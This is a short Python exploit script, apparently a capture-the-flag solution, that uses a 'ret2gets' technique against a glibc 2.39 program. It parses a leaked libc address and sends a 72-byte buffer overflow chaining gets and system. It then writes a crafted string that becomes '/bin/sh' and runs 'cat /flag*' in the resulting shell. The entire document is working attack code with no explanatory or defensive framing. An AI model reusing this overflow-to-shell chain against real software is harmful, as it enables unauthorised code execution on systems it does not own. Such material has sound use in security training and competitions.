"""ret2gets: after main's gets, rdi = _IO_stdfile_0_lock; gets(lock) then system(lock)."""
import re, struct, sys, time
GETS = int(sys.argv[1], 16) if len(sys.argv) > 1 else 0x87080  # matched remote (2.39-0ubuntu8.4-8.7 gets offset)
line = sys.stdin.buffer.readline()
leak = int(re.search(rb"0x[0-9a-f]+", line).group(0), 16)
base = leak - 0x60100
p = lambda x: struct.pack("<Q", base + x)
sys.stdout.buffer.write(b"A" * 72 + p(GETS) + p(0x58750) + b"\n"); sys.stdout.buffer.flush()
time.sleep(0.5)
sys.stdout.buffer.write(b"/bin" + bytes([ord("/") + 1]) + b"sh\x00\n"); sys.stdout.buffer.flush()
time.sleep(1.5)
sys.stdout.buffer.write(b"cat /flag*; echo DONE\n"); sys.stdout.buffer.flush()
time.sleep(2)
sys.stderr.write(repr(sys.stdin.buffer.read1(4096)) + "\n")
